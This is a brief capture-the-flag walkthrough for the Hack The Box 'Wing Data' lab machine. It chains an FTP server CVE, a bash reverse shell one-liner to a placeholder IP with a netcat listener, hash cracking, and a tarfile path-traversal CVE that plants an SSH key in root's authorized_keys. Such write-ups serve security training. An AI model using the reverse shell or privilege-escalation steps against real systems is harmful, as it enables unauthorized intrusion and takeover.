# Wing Data

My guide on exploiting hack the box's wing data machine.

## Steps

- nmap shows open ports 22 and 80 with the domain ftp.wingdata.htb
- visit ftp.wingdata.htb and find a version of ftp bellow.
- [CVE2025-47812](https://www.exploit-db.com/exploits/52347) (script bellow)
- put a reverse shell in there as payload ``` bash -i >& /dev/tcp/x.x.x.x/9001 0>&1 ```
- start a listener on your machine ``` nc -lvnp 9001 ```
- get access to webserver user
- find wacky.xml file that contains a weak hash, use hashcat to crack it with a wordlist
- login as wacky and get the user flag
- see what this user can run as root ``` sudo -l ```
- inspect the listed script and python version
- find the directory where the tar files are uncompressed and where they are mooved to.
- write a python script to make such archive based on [CVE-2025-4138](https://www.cve.org/CVERecord?id=CVE-2025-4138) (```tarmaker.py```)
- this exploit allows unauthorized writing outside of specified dir so we use it to write our ssh key to ```/root/.ssh/authorized_keys/```
- generate a ssh key on your machine ```ssh-keygen -f wingdata-root```
- copy the key to the target machine, run the python script inside backup directory or whereever you have the permissions. The python script now made a tar archive.
- run the backup script, use full path names for python3 and the script
- when completed, ssh into root@x.x.x.x -i your_key
- get the root flag